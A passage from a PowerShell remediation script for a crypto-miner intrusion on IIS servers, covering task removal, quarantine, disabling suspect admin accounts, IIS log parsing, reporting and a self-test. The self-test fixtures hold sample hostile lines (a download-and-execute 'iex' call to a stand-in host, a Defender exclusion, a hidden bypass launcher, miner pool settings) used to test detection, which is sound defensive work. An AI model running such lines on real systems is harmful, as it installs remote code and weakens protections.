                Unregister-ScheduledTask -TaskPath $t.TaskPath -TaskName $t.TaskName -Confirm:$false -ErrorAction Stop
                Add-Action 'Remove scheduled task' $tag 'OK' "attacker DeviceHealth path; XML saved in evidence; command: $cmd"
            } catch { Add-Action 'Remove scheduled task' $tag 'FAILED' $_.Exception.Message }
        }
    }
    foreach ($d in $stage) {
        try {
            $pre = $d.TrimEnd('\') + '\'
            foreach ($p in @(Get-CimInstance Win32_Process -ErrorAction SilentlyContinue | Where-Object { $_.ExecutablePath -and $_.ExecutablePath.StartsWith($pre,'OrdinalIgnoreCase') })) {
                try { Stop-Process -Id $p.ProcessId -Force -ErrorAction Stop; Add-Action 'Stop process' "PID $($p.ProcessId) $($p.Name)" 'OK' "runs from attacker staging folder $d" } catch { Add-Action 'Stop process' "PID $($p.ProcessId) $($p.Name)" 'FAILED' $_.Exception.Message }
            }
            $dst = Join-Path $qDir ('folder_' + [IO.Path]::GetFileName($d.TrimEnd('\')) + '_' + [guid]::NewGuid().ToString('N').Substring(0,8))
            Move-Item -LiteralPath $d -Destination $dst -Force -ErrorAction Stop
            & icacls.exe $dst /deny '*S-1-1-0:(OI)(CI)(X)' /Q 2>$null | Out-Null
            Add-Action 'Quarantine folder' $d 'OK' "attacker staging folder moved to $dst"
        } catch { Add-Action 'Quarantine folder' $d 'FAILED' $_.Exception.Message }
    }
}
function Disable-SuspectAdmins([string]$evDir) {
    # non-built-in local Administrators whose password was set on/after the incident start. Disabled, never deleted.
    try {
        $gname = ((New-Object Security.Principal.SecurityIdentifier('S-1-5-32-544')).Translate([Security.Principal.NTAccount]).Value -split '\\')[-1]
        $g = [ADSI]("WinNT://$env:COMPUTERNAME/$gname,group")
        $cands = @(); $builtinEnabled = $false
        $svcUsers = @('cloudbase-init'); try { $svcUsers += @(Get-CimInstance Win32_Service -ErrorAction Stop | ForEach-Object { ([string]$_.StartName -split '\\')[-1] } | Where-Object { $_ }) } catch {}
        foreach ($m in @($g.psbase.Invoke('Members'))) {
            $mp  = [string]$m.GetType().InvokeMember('ADsPath','GetProperty',$null,$m,$null)
            $cls = [string]$m.GetType().InvokeMember('Class','GetProperty',$null,$m,$null)
            if ($cls -ne 'User' -or $mp -notmatch ('(?i)/' + [regex]::Escape($env:COMPUTERNAME) + '/')) { continue }
            $u = [ADSI]$mp
            if ($svcUsers -contains [string]$u.Name.Value) { continue }
            $sid = (New-Object Security.Principal.SecurityIdentifier([byte[]]$u.objectSid.Value,0)).Value
            $disabled = [bool]([int]$u.UserFlags.Value -band 2)
            if ($sid -match '-500$') { if (-not $disabled) { $builtinEnabled = $true }; continue }
            if ($disabled) { continue }
            $set = (Get-Date).AddSeconds(-[double]$u.PasswordAge.Value)
            if ($set -ge [datetime]'2026-12-08') { $cands += [pscustomobject]@{ U=$u; Name=[string]$u.Name.Value; Sid=$sid; Set=(Utc $set) } }
        }
        foreach ($x in $cands) {
            if (-not $builtinEnabled) { Add-Action 'Disable account' $x.Name 'left for review' "password set $($x.Set); not disabled because the built-in Administrator is disabled (would leave no usable admin)"; continue }
            try {
                Add-Content -LiteralPath (Join-Path $evDir 'accounts_disabled.txt') -Value "$($x.Name) $($x.Sid) password-set $($x.Set)" -Encoding UTF8
                $x.U.UserFlags.Value = ([int]$x.U.UserFlags.Value -bor 2); $x.U.SetInfo()
                Add-Action 'Disable account' $x.Name 'OK' "local Administrators member, password set $($x.Set); re-enable with: net user `"$($x.Name)`" /active:yes"
            } catch { Add-Action 'Disable account' $x.Name 'FAILED' $_.Exception.Message }
        }
    } catch { Add-Action 'Disable suspect admin accounts' '' 'FAILED' $_.Exception.Message }
}

# ---------------- quick pass: stop known-hash miners before the long scan ----------------
$script:QuickMeta = @(); $script:QuickNames = @()
function Invoke-QuickPass([string]$runDir,[string]$qDir) {
    Write-Host "[$(Get-Date -f HH:mm:ss)] quick pass: running processes against known incident files..."
    $hashIdx=@{}; $sizes = New-Object 'System.Collections.Generic.HashSet[long]'
    foreach ($h in $IncidentHashes) { $hashIdx[$h.Sha]=$h; [void]$sizes.Add([long]$h.Size) }
    $procs = @(); try { $procs = @(Get-CimInstance Win32_Process -ErrorAction Stop | Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine,CreationDate) } catch { Write-Host "quick pass skipped: $($_.Exception.Message)"; return }
    try { $procs | Export-Csv (Join-Path $runDir 'processes-before-quickpass.csv') -NoTypeInformation } catch {}
    $seen=@{}; $hits = New-Object System.Collections.ArrayList
    foreach ($p in $procs) {
        if ([int]$p.ProcessId -le 4 -or [int]$p.ProcessId -eq $PID) { continue }
        $paths = @(); if ($p.ExecutablePath) { $paths += (Normalize-Path $p.ExecutablePath) }
        $paths += @(Get-PathsFromText ([string]$p.CommandLine) | Where-Object { -not (Test-UnderWindows $_) })
        foreach ($f in @($paths | Where-Object { $_ } | Select-Object -Unique)) {
            $k = $f.ToLowerInvariant()
            if (-not $seen.ContainsKey($k)) {
                $seen[$k] = $null
                try { $fi = New-Object IO.FileInfo($f); if ($fi.Exists -and $sizes.Contains([long]$fi.Length)) { $sha = (Get-FileHash -LiteralPath $f -Algorithm SHA256 -ErrorAction Stop).Hash.ToLowerInvariant(); if ($hashIdx.ContainsKey($sha)) { $seen[$k] = $hashIdx[$sha] } } } catch {}
            }
            if ($seen[$k]) { [void]$hits.Add([pscustomobject]@{ Proc=$p; File=$f; Hit=$seen[$k] }) }
        }
    }
    if ($hits.Count -eq 0) { Write-Host "[$(Get-Date -f HH:mm:ss)] quick pass: no running process uses a known incident file (the full scan follows)."; return }
    if (-not $KeepIis) { Disable-Iis }
    foreach ($h in ($hits | Sort-Object { $_.Proc.ProcessId } -Unique)) {
        $pi = [pscustomobject]@{ Pid=[int]$h.Proc.ProcessId; Name=$h.Proc.Name; Created=$h.Proc.CreationDate; Exe=$h.Proc.ExecutablePath; Cmd=$h.Proc.CommandLine }
        Stop-VerifiedProcess $pi "quick pass: uses incident file $($h.File) ($($h.Hit.Desc))"
        $script:QuickNames += [string]$h.Proc.Name
    }
    foreach ($f in @($hits | ForEach-Object { $_.File } | Select-Object -Unique)) {
        $hit = $seen[$f.ToLowerInvariant()]
        $c = [pscustomobject]@{ Path=$f; Protected=$false; Facts=(Get-FileFacts $f $false); Reason="verified incident hash (quick pass): $($hit.Desc)"; Evidence=@("SHA-256 matches incident file: $($hit.Desc)","was in use by a running process") }
        $m = Move-ToQuarantine $c $qDir; if ($m) { $script:QuickMeta += $m }
    }
    Write-Host "[$(Get-Date -f HH:mm:ss)] quick pass: stopped $(@($hits | ForEach-Object { $_.Proc.ProcessId } | Select-Object -Unique).Count) process(es), quarantined $($script:QuickMeta.Count) file(s). Full scan follows."
}

# ---------------- full system detection ----------------
function Invoke-SystemDetection([string[]]$SweepOverride) {
    $light = $PSBoundParameters.ContainsKey('SweepOverride')
    $ctx = New-Ctx; $ctx.ExcludeRoots = @(($IRRoot.TrimEnd('\') + '\'))
    if ($env:WD_SELF) { $ctx.ExcludeRoots += $env:WD_SELF }
    Write-Host "[$(Get-Date -f HH:mm:ss)] processes, connections, autostarts..."
    $procs = Get-ProcSnapshot; $conns = Get-ConnSnapshot; $persist = Get-PersistenceInventory
    Write-Host "[$(Get-Date -f HH:mm:ss)] Defender state and event-log history..."
    $def = Get-DefenderState; $hist = Get-CommandHistory
    $fixed = @(); $driveNotes=@()
    foreach ($d in [IO.DriveInfo]::GetDrives()) { if ($d.DriveType -eq 'Fixed') { if ($d.IsReady) { $fixed += $d.RootDirectory.FullName } else { $driveNotes += "$($d.Name) not ready" } } }
    if ($driveNotes) { Add-Coverage 'Fixed drives' 'Partial' ($driveNotes -join '; ') }
    $sd = $env:SystemDrive + '\'
    $recentRoots = @($env:ProgramData, (Join-Path $sd 'Users\Public'), (Join-Path $env:windir 'Temp'), (Join-Path $sd 'inetpub\wwwroot'))
    try { foreach ($u in @(Get-ChildItem (Join-Path $sd 'Users') -Directory -Force -ErrorAction Stop)) { $recentRoots += Join-Path $u.FullName 'AppData' } } catch {}
    $std = @('windows','program files','program files (x86)','programdata','users','perflogs','recovery','$recycle.bin','system volume information','inetpub','$windows.~bt','$windows.~ws','$winreagent','config.msi','documents and settings')
    foreach ($r in $fixed) { try { foreach ($x in @(Get-ChildItem -LiteralPath $r -Directory -Force -ErrorAction Stop)) { if ($std -notcontains $x.Name.ToLower()) { $recentRoots += $x.FullName } } } catch {} }
    Write-Host "[$(Get-Date -f HH:mm:ss)] scanning $(if ($light) {'previously affected folders'} else {'fixed drives ' + ($fixed -join ',')}) and recent files..."
    $sweepRoots = $fixed; if ($light) { $sweepRoots = @($SweepOverride | Where-Object { $_ -and (Test-Path -LiteralPath $_) } | Select-Object -Unique) }
    $det = Invoke-Detection $ctx $procs $conns $persist $def $hist $IncidentHashes $sweepRoots $recentRoots
    if ($det.Sweep) { $st = $(if ($det.Sweep.DirErrors) {'Partial'} else {'OK'}); Add-Coverage 'Hash sweep of fixed drives' $st ("engine: $($det.Sweep.Engine); roots: $($sweepRoots -join ',') files seen: $($det.Sweep.FilesSeen), hashed (size-matched): $($det.Sweep.Hashed), matches: $($det.Sweep.Matches), unreadable: $($det.Sweep.DirErrors)" + $(if ($det.Sweep.ErrorSamples.Count) { "; e.g. " + ($det.Sweep.ErrorSamples -join ' ; ') } else { '' })) }
    if ($det.Recent) { Add-Coverage 'Recent executables/scripts' $(if ($det.Recent.Truncated -or $det.Recent.Errors) {'Partial'} else {'OK'}) "$($det.Recent.Files) files examined; truncated=$($det.Recent.Truncated); unreadable dirs=$($det.Recent.Errors)" }
    Write-Host "[$(Get-Date -f HH:mm:ss)] IIS logs..."
    if (-not $script:Fast -and $script:FastError) { Add-Coverage 'Compiled scanner' 'Skipped' "using slower PowerShell fallback: $script:FastError" }
    $iis = Get-IisExploitEvidence $ctx (Get-IisLogDirs)
    Write-Host "[$(Get-Date -f HH:mm:ss)] local accounts and firewall rules..."
    Get-AccessEvidence $ctx
    # report-only artefacts of the same intrusion set (names differ per server; contents are not verified here)
    try {
        foreach ($d in @(Get-ChildItem -LiteralPath $env:ProgramData -Directory -Force -Filter 'DeviceHealth_*' -ErrorAction SilentlyContinue)) { if (Test-Path -LiteralPath (Join-Path $d.FullName 'task.xml')) { [void]$ctx.HostEvidence.Add("Attacker staging folder $($d.FullName) (payload.dat + task.xml for a scheduled task under \Microsoft\Windows\DeviceHealth\) - review and remove") } }
        $ecs = Join-Path $env:windir 'Temp\EdgeComponentStaging'; if (Test-Path -LiteralPath $ecs) { [void]$ctx.HostEvidence.Add("Folder $ecs exists (portable Python used by the remote-access backdoor) - review and remove") }
        foreach ($pf in @($ctx.Persist | Where-Object { $_.Entry.Type -eq 'ScheduledTask' -and $_.Entry.Name -like '\Microsoft\Windows\DeviceHealth\*' })) { [void]$ctx.HostEvidence.Add("Scheduled task in the attacker's DeviceHealth path: $($pf.Entry.Name) :: $($pf.Entry.Command) - review and remove") }
    } catch {}
    Write-Host "[$(Get-Date -f HH:mm:ss)] detection finished."
    try { $dns = @(Get-DnsClientCache -ErrorAction Stop | Where-Object { $n=$_.Entry; @($IocDomains | Where-Object { $n -like "*$_" }).Count -gt 0 })
          foreach ($x in $dns) { [void]$ctx.HostEvidence.Add("DNS cache contains incident/pool domain $($x.Entry) -> $($x.Data) (not attributable to a process)") } } catch {}
    return [pscustomobject]@{ Ctx=$ctx; Procs=$procs; Conns=$conns; Defender=$def; Iis=$iis; Exposure=(Get-Exposure) }
}

# ---------------- reporting ----------------
function Get-HostVerdict($ctx) {
    $conf = @($ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Confirmed' }) + @($ctx.Persist | Where-Object { $_.Verdict -eq 'Confirmed' })
    $susp = @($ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Suspicious' }) + @($ctx.Persist | Where-Object { $_.Verdict -eq 'Suspicious' })
    $incomplete = @($script:Coverage | Where-Object { $_.Status -in 'Failed','Partial' })
    if ($conf.Count) { $v='CONFIRMED INFECTION' } elseif ($susp.Count -or $ctx.HostEvidence.Count) { $v='SUSPICIOUS FINDINGS - REVIEW REQUIRED' } elseif ($incomplete.Count) { $v='INCOMPLETE VERIFICATION - no indicators in the checks that completed' } else { $v='NO INDICATORS FOUND WITHIN THE CHECKS PERFORMED' }
    return [pscustomobject]@{ Verdict=$v; Confirmed=$conf.Count; Suspicious=$susp.Count; Coverage=$(if ($incomplete.Count) {'INCOMPLETE'} else {'COMPLETE'}) }
}
function Write-Report($title,$sys,$hv,$extra) {
    if (-not (Test-Path $RepDir)) { New-Item -ItemType Directory -Path $RepDir -Force | Out-Null }
    $base = Join-Path $RepDir ("{0}_{1}_{2}" -f $env:COMPUTERNAME,$Mode,$RunId)
    $L = New-Object System.Collections.ArrayList
    function A($s) { [void]$L.Add($s) }
    A "Webdade-Miner-Remediation $ScriptVersion  mode=$Mode  host=$env:COMPUTERNAME  run=$RunId  user=$([Security.Principal.WindowsIdentity]::GetCurrent().Name) admin=$(Test-Admin)"
    A ('=' * 100)
    A "RESULT: $($hv.Verdict)"
    A "Coverage of checks: $($hv.Coverage)   Confirmed items: $($hv.Confirmed)   Suspicious items: $($hv.Suspicious)"
    if ($extra.CleanupStatus) { A "Cleanup: $($extra.CleanupStatus)" }
    if ($extra.Return) { A "Return of infection after cleanup: $($extra.Return)" }
    A "Reboot pending: $(if ($extra.Reboot) { $extra.Reboot -join ', ' } else { 'no' })   (this script never reboots)"
    A 'NOTE: a clean result or a successful cleanup is NOT proof that a previously compromised server is safe.'
    A ''
    $e = $sys.Exposure; A "== Exposure =="; A "OS: $($e.OS) build $($e.Build); IIS installed: $($e.IIS); ASP.NET 4.x: $($e.AspNet45); .NET 4 release: $($e.NetRelease)"
    A ''
    A '== Confirmed items =='
    foreach ($c in @($sys.Ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Confirmed' } | Sort-Object Path)) {
        A "* $($c.Path)"; A "    reason: $($c.Reason)"; A "    sha256: $($c.Facts.Sha256)  size: $($c.Facts.Size)  created: $($c.Facts.CreatedUtc)  modified: $($c.Facts.ModifiedUtc)  signature: $($c.Facts.Sig) $($c.Facts.Signer)  version: $($c.Facts.Company) / $($c.Facts.Description) / $($c.Facts.OriginalName)"
        A "    found via: $($c.Sources -join '; ')"
        foreach ($x in $c.Evidence) { A "    - $x" }
        foreach ($p in $c.Procs) { A "    process: PID $($p.Pid) $($p.Name) started $(Utc $p.Created) link=$($p.Link) chain [$($p.Chain)] cmd: $($p.Cmd)" }
        foreach ($p in $c.PersistRefs) { A "    started by: $($p.Type) $($p.Name) :: $($p.Command)" }
    }
    A ''; A '== Suspicious items (not changed; review) =='
    foreach ($c in @($sys.Ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Suspicious' } | Sort-Object Path)) {
        A "* $($c.Path)  sha256: $($c.Facts.Sha256)  modified: $($c.Facts.ModifiedUtc)  sig: $($c.Facts.Sig)"; A "    reason: $($c.Reason)"
        foreach ($x in $c.Evidence) { A "    - $x" }; foreach ($w in $c.Weak) { A "    - weak: $w" }
        foreach ($p in $c.Procs) { A "    process: PID $($p.Pid) $($p.Name) chain [$($p.Chain)] cmd: $($p.Cmd)" }
        foreach ($p in $c.PersistRefs) { A "    started by: $($p.Type) $($p.Name) :: $($p.Command)" }
    }
    A ''; A '== Autostart / persistence findings =='
    foreach ($pf in @($sys.Ctx.Persist | Where-Object { $_.Verdict -ne 'None' })) { A "* [$($pf.Verdict)] $($pf.Entry.Type) $($pf.Entry.Name) state=$($pf.Entry.State)"; A "    command: $($pf.Entry.Command)"; A "    reason: $($pf.Reason)" }
    A ''; A '== Host-level evidence (exploitation, history, network) =='
    foreach ($h in $sys.Ctx.HostEvidence) { A "- $h" }
    A ''; A '== Microsoft Defender =='
    A "Status: $($sys.Defender.Status)"
    A "Exclusions (path): $(@($sys.Defender.ExclusionPath) -join '; ')"; A "Exclusions (process): $(@($sys.Defender.ExclusionProcess) -join '; ')"; A "Exclusions (extension): $(@($sys.Defender.ExclusionExtension) -join '; ')"
    foreach ($d in @($sys.Defender.Detections)) { A "  detection: $($d.Threat) $($d.Time) $($d.Raw)" }
    if ($extra.Patch) { A ''; A '== Security updates =='; A "Source: $($extra.Patch.Source)"
        foreach ($t in $extra.Patch.Targets) { A "* $($t.Label) [$($t.KB)]: $($t.Status)"; if ($t.Update) { A "    update: $($t.Update)" }; if ($t.Detail) { A "    detail: $($t.Detail)" } }
        foreach ($er in $extra.Patch.Errors) { A "  error: $er" } }
    if ($extra.Defscan) { A ''; A '== Defender scan during /apply =='; A $extra.Defscan }
    A ''; A '== Actions =='
    if ($script:Actions.Count -eq 0) { A '(none - read-only run)' }
    foreach ($a in $script:Actions) { A "$($a.TimeUtc)Z  $($a.Action)  $($a.Target)  => $($a.Result)  $($a.Detail)" }
    A ''; A '== Failures / incomplete actions =='
    if ($script:Failures.Count -eq 0) { A '(none)' } else { foreach ($f in $script:Failures) { A "- $f" } }
    if ($extra.Notes) { A ''; A '== Notes =='; foreach ($n in $extra.Notes) { A "- $n" } }
    A ''; A '== Coverage of checks =='
    foreach ($c in $script:Coverage) { A ("{0,-45} {1,-12} {2}" -f $c.Check,$c.Status,$c.Detail) }
    $L | Set-Content ($base + '.txt') -Encoding UTF8
    $json = [ordered]@{ Version=$ScriptVersion; Mode=$Mode; Host=$env:COMPUTERNAME; RunId=$RunId; Result=$hv; Extra=$extra
        Items=@($sys.Ctx.Cands.Values | Where-Object { $_.Verdict -ne 'None' } | ForEach-Object { [ordered]@{Path=$_.Path;Verdict=$_.Verdict;Reason=$_.Reason;Facts=$_.Facts;Evidence=@($_.Evidence);Weak=@($_.Weak);Sources=@($_.Sources)} })
        Persistence=@($sys.Ctx.Persist | Where-Object { $_.Verdict -ne 'None' } | ForEach-Object { [ordered]@{Verdict=$_.Verdict;Type=$_.Entry.Type;Name=$_.Entry.Name;Command=$_.Entry.Command;Reason=$_.Reason} })
        HostEvidence=@($sys.Ctx.HostEvidence); Actions=@($script:Actions); Failures=@($script:Failures); Coverage=@($script:Coverage) }
    try { $json | ConvertTo-Json -Depth 7 | Set-Content ($base + '.json') -Encoding UTF8 } catch {}
    $L | ForEach-Object { Write-Host $_ }
    Write-Host ''; Write-Host ('=' * 78)
    Write-Host "RESULT : $($hv.Verdict)"
    if ($extra.CleanupStatus) { Write-Host "CLEANUP: $($extra.CleanupStatus)" }
    if ($extra.Return) { Write-Host "RETURN : $($extra.Return)" }
    if ($extra.Patch) { foreach ($t in $extra.Patch.Targets) { Write-Host "UPDATE : $($t.KB) - $($t.Status)" } }
    $w3 = Get-Service W3SVC -ErrorAction SilentlyContinue; if ($w3) { Write-Host "IIS    : $($w3.Status) / $($w3.StartType)" }
    if ($extra.Patch -and @($extra.Patch.Targets | Where-Object { $_.Status -notlike 'Installed*' }).Count) { Write-Host 'UPDATE : NOT ALL FIXES ARE INSTALLED - open Settings > Windows Update and click "Install all", then reboot.' }
    Write-Host "REBOOT : $(if ($extra.Reboot) { 'REQUIRED (' + ($extra.Reboot -join ', ') + ') - reboot manually, then run this file with /verify' } else { 'not pending' })"
    Write-Host 'A cleanup is not proof that a compromised server is safe: change all passwords and plan a rebuild.'
    Write-Host "Report : $base.txt"
    Write-Host ('=' * 78)
    return $base
}
function Get-ExitCode($hv,$extra) {
    if ($extra.CleanupStatus -like 'INCOMPLETE*') { return 4 }
    if ($hv.Verdict -like 'CONFIRMED*') { return 2 }
    if ($hv.Verdict -like 'SUSPICIOUS*') { return 1 }
    if ($hv.Coverage -eq 'INCOMPLETE') { return 3 }
    return 0
}

# ---------------- self test (harmless fixtures only) ----------------
function Invoke-SelfTest {
    $root = Join-Path $env:TEMP ("WD-SelfTest-" + [guid]::NewGuid().ToString('N').Substring(0,8))
    $pass=0; $fail=0
    function Check($name,$cond) { if ($cond) { $script:stPass++; Write-Host "PASS  $name" } else { $script:stFail++; Write-Host "FAIL  $name" } }
    $script:stPass=0; $script:stFail=0
    New-Item -ItemType Directory -Path "$root\a\deep\relocated","$root\svc","$root\pub","$root\legit","$root\amb","$root\q" -Force | Out-Null
    # F1: harmless file whose hash is registered as a TEST incident hash, renamed and relocated
    $f1 = "$root\a\deep\relocated\totally-renamed.bin"; [IO.File]::WriteAllText($f1,'WEBDADE SELFTEST HASH FIXTURE - harmless text')
    $h1 = (Get-FileHash $f1 -Algorithm SHA256).Hash.ToLowerInvariant()
    $testHashes = @(@{ Sha=$h1; Size=(Get-Item $f1).Length; Role='miner'; Desc='SELFTEST fixture hash' })
    # F2: unseen miner variant: renamed exe placeholder + config with pool/donate/randomx, launched by a task, process with miner args + pool port
    $f2 = "$root\svc\hostupd.exe"; [IO.File]::WriteAllText($f2,'MZ harmless placeholder, not a program')
    $f2c= "$root\svc\settings.json"; [IO.File]::WriteAllText($f2c,'{"donate-level": 0, "randomx": {"mode":"auto"}, "pools":[{"url":"stratum+tcp://pool.invalid.example:3333"}]}')
    # F3: downloader/watchdog script with Defender tampering, started by Run key, covered by an exclusion
    $f3 = "$root\pub\upd.ps1"; [IO.File]::WriteAllText($f3,"while(`$true){ if(-not (Get-Process zz -EA 0)){ Start-Process '$f2' } ; (New-Object Net.WebClient).DownloadString('http://example.invalid/a') | iex ; Add-MpPreference -ExclusionPath 'C:\x' }")
    # F4: legitimate signed file with a miner-like name; F4b: normal config
    $f4 = "$root\legit\xmrig.exe"; $src = @("$env:windir\System32\notepad.exe","$env:windir\System32\cmd.exe") | Where-Object { Test-Path $_ } | Select-Object -First 1; Copy-Item $src $f4
    $f4b= "$root\legit\appsettings.json"; [IO.File]::WriteAllText($f4b,'{"Logging":{"LogLevel":"Information"},"port":8080}')
    # F5: ambiguous: unsigned exe connected to a pool port only
    $f5 = "$root\amb\helper.exe"; [IO.File]::WriteAllText($f5,'MZ harmless placeholder 2')
    $now = Get-Date
    $procs = @(
        [pscustomobject]@{ProcessId=90001;ParentProcessId=90000;Name='hostupd.exe';ExecutablePath=$f2;CommandLine="`"$f2`" --donate-level 0 -o pool.invalid.example:3333 -u x";CreationDate=$now},
        [pscustomobject]@{ProcessId=90002;ParentProcessId=90000;Name='powershell.exe';ExecutablePath="$env:windir\System32\WindowsPowerShell\v1.0\powershell.exe";CommandLine="powershell -w hidden -ep bypass -File `"$f3`"";CreationDate=$now},
        [pscustomobject]@{ProcessId=90003;ParentProcessId=90000;Name='xmrig.exe';ExecutablePath=$f4;CommandLine="`"$f4`"";CreationDate=$now},
        [pscustomobject]@{ProcessId=90004;ParentProcessId=90000;Name='helper.exe';ExecutablePath=$f5;CommandLine="`"$f5`"";CreationDate=$now})
    $conns = @([pscustomobject]@{OwningProcess=90001;RemoteAddress='203.0.113.10';RemotePort=3333;State='Established'},
               [pscustomobject]@{OwningProcess=90004;RemoteAddress='203.0.113.11';RemotePort=14444;State='Established'})
    $persist = @([pscustomobject]@{Type='ScheduledTask';Name='\SelfTest\HostUpd';Command="`"$f2`"";State='Ready';Key=@{}},
                 [pscustomobject]@{Type='RunKey';Name='HKLM\...\Run\upd';Command="powershell -w hidden -ep bypass -File $f3";State='';Key=@{}},
                 [pscustomobject]@{Type='ScheduledTask';Name='\SelfTest\Legit';Command="`"$f4`"";State='Ready';Key=@{}})
    $def = [ordered]@{ Available=$true; Active=$true; Status='mock'; Detections=@(); ExclusionPath=@("$root\pub"); ExclusionProcess=@(); ExclusionExtension=@(); ExclusionsReadable=$true }
    $ctx = New-Ctx
    [void](Invoke-Detection $ctx $procs $conns $persist $def @() $testHashes @($root) @())
    $g = { param($p) $ctx.Cands[(Normalize-Path $p).ToLowerInvariant()] }
    Check 'F1 renamed+relocated file matched by hash sweep -> Confirmed' ((& $g $f1).Verdict -eq 'Confirmed')
    Check 'F2 unseen miner variant (task+miner args+pool traffic) -> Confirmed' ((& $g $f2).Verdict -eq 'Confirmed')
    Check 'F2 config next to confirmed miner -> Confirmed' ((& $g $f2c).Verdict -eq 'Confirmed')
    Check 'F3 watchdog/downloader script (static+persist+exclusion+hidden host) -> Confirmed' ((& $g $f3).Verdict -eq 'Confirmed')
    Check 'F3 exclusion recorded for removal' (@((& $g $f3).Exclusions).Count -ge 1)
    $c4 = & $g $f4
    Check 'F4 legit signed file named xmrig.exe -> not Confirmed' ($c4 -and $c4.Verdict -ne 'Confirmed')
    $c4b = & $g $f4b
    Check 'F4b normal config -> not flagged' (-not $c4b -or $c4b.Verdict -eq 'None')
    Check 'F5 pool-port connection only -> Suspicious (no action)' ((& $g $f5).Verdict -eq 'Suspicious')
    $pt = @($ctx.Persist | Where-Object { $_.Entry.Name -eq '\SelfTest\HostUpd' })[0]
    Check 'Task launching confirmed miner -> persistence Confirmed' ($pt.Verdict -eq 'Confirmed')
    $pl = @($ctx.Persist | Where-Object { $_.Entry.Name -eq '\SelfTest\Legit' })[0]
    Check 'Task launching legit file -> not Confirmed' ($pl.Verdict -ne 'Confirmed')
    # IIS log parser
    New-Item -ItemType Directory -Path "$root\iis\W3SVC1" -Force | Out-Null
    $iisLines = @('#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken',
        '2026-12-09 14:12:58 10.0.0.1 GET /x/Windows/WinSxS/x86_netfx4-aspnet_webadmin_selftest/default.aspx - 80 - 203.0.113.5 ua - 200 0 0 10',
        '2026-12-09 14:13:00 10.0.0.1 GET /x/aspnet_webadmin_selftest/default.aspx - 80 - 203.0.113.6 ua - 404 0 0 10',
        '2026-12-09 14:13:01 10.0.0.1 GET /index.htm - 80 - 203.0.113.7 ua - 200 0 0 10')
    [IO.File]::WriteAllLines("$root\iis\W3SVC1\u_ex261209.log",$iisLines)
    $ictx = New-Ctx; $ir = Get-IisExploitEvidence $ictx @("$root\iis")
    Check "IIS log parser: 2 exploit-pattern requests, 1 answered 200" ($ir.Attempts -eq 2 -and $ir.Successes -eq 1 -and $ir.FirstSuccess -eq '2026-12-09 14:12:58Z')
    Check 'Shared folders are excluded from the same-folder rule' ((Test-SharedDir $env:ProgramData) -and (Test-SharedDir 'C:\') -and (Test-SharedDir 'C:\Users\Public') -and -not (Test-SharedDir 'C:\Runtime'))
    $adm = [pscustomobject]@{ Cats=@{PERSIST=$true;PROCESS=$true;STATIC=$true}; Weak=@(); Protected=$false; DefenderThreat='' }
    Check 'Decision: admin-style script (autostart+running+download code, no mining evidence) -> not Confirmed' ((Get-Decision $adm)[0] -eq 'Suspicious')
    $mq1 = [pscustomobject]@{ Cats=@{STATIC=$true;MINERCONTENT=$true;MASQ=$true}; Weak=@(); Protected=$false; DefenderThreat=''; Procs=@(1) }
    Check 'Decision: running unsigned file with miner driver + fake vendor info -> Confirmed' ((Get-Decision $mq1)[0] -eq 'Confirmed')
    $mq2 = [pscustomobject]@{ Cats=@{STATIC=$true;MINERCONTENT=$true;MASQ=$true}; Weak=@(); Protected=$false; DefenderThreat=''; Procs=@() }
    Check 'Decision: same file not running and no autostart -> Suspicious only' ((Get-Decision $mq2)[0] -eq 'Suspicious')
    $mq3 = [pscustomobject]@{ Cats=@{STATIC=$true;MINERCONTENT=$true;MASQ=$true}; Weak=@(); Protected=$true; DefenderThreat=''; Procs=@(1) }
    Check 'Decision: protected/signed file is never auto-actioned' ((Get-Decision $mq3)[0] -ne 'Confirmed')
    # decision function: single weak/indep signals never confirm
    $only = [pscustomobject]@{ Cats=@{NETWORK=$true}; Weak=@('unsigned'); Protected=$false; DefenderThreat='' }
    Check 'Decision: pool connection + unsigned only -> Suspicious' ((Get-Decision $only)[0] -eq 'Suspicious')
    $nm = [pscustomobject]@{ Cats=@{}; Weak=@("name/path resembles incident lead 'netsvc'"); Protected=$false; DefenderThreat='' }
    Check 'Decision: lead name only -> None' ((Get-Decision $nm)[0] -eq 'None')
    $pr = [pscustomobject]@{ Cats=@{PERSIST=$true;PROCESS=$true;HISTORY=$true}; Weak=@(); Protected=$false; DefenderThreat='' }
    Check 'Decision: persistence+process+history without content -> not Confirmed' ((Get-Decision $pr)[0] -ne 'Confirmed')
    # quarantine logic on fixtures only
    $script:Actions.Clear(); $script:Failures.Clear()
    $m1 = Move-ToQuarantine (& $g $f1) "$root\q"
    Check 'Quarantine moved F1 and kept metadata' ($m1 -and -not (Test-Path $f1) -and (Test-Path ($m1.OriginalPath)) -eq $false -and @(Get-ChildItem "$root\q" -Filter '*.json').Count -ge 1)
    [IO.File]::AppendAllText($f2c,' ')   # modify after detection
    $m2 = Move-ToQuarantine (& $g $f2c) "$root\q"
    Check 'Quarantine refuses file changed after detection' (-not $m2 -and (Test-Path $f2c))
    $m3 = Move-ToQuarantine (& $g $f1) "$root\q"
    Check 'Repeated quarantine is safe (already absent)' (-not $m3 -and @($script:Actions | Where-Object { $_.Result -eq 'already absent' }).Count -ge 1)
    Check 'Legit file untouched' (Test-Path $f4)
    $script:Actions.Clear(); $script:Failures.Clear()
    try { Remove-Item -LiteralPath $root -Recurse -Force -ErrorAction Stop } catch { Write-Host "note: could not remove $root : $($_.Exception.Message)" }
    Write-Host "scanner engine: $(if ($script:Fast) {'compiled (parallel)'} else {'powershell fallback: ' + $script:FastError})"
    Write-Host ''; Write-Host "SELFTEST: $script:stPass passed, $script:stFail failed"
    if ($script:stFail) { return 1 } else { return 0 }
}

# ======================================================================
#  main
# ======================================================================
if ($Mode -eq 'selftest') { [Environment]::Exit((Invoke-SelfTest)) }
if ($Mode -eq 'auto') {
    Write-Host '=== Step 1/2: self-test on harmless fixtures ==='
    $stRc = Invoke-SelfTest
    $script:Coverage.Clear(); $script:Actions.Clear(); $script:Failures.Clear()
    if ($stRc -ne 0) { Write-Host 'SELF-TEST FAILED - cleanup was NOT started. Send the output above to the incident team.'; [Environment]::Exit(6) }
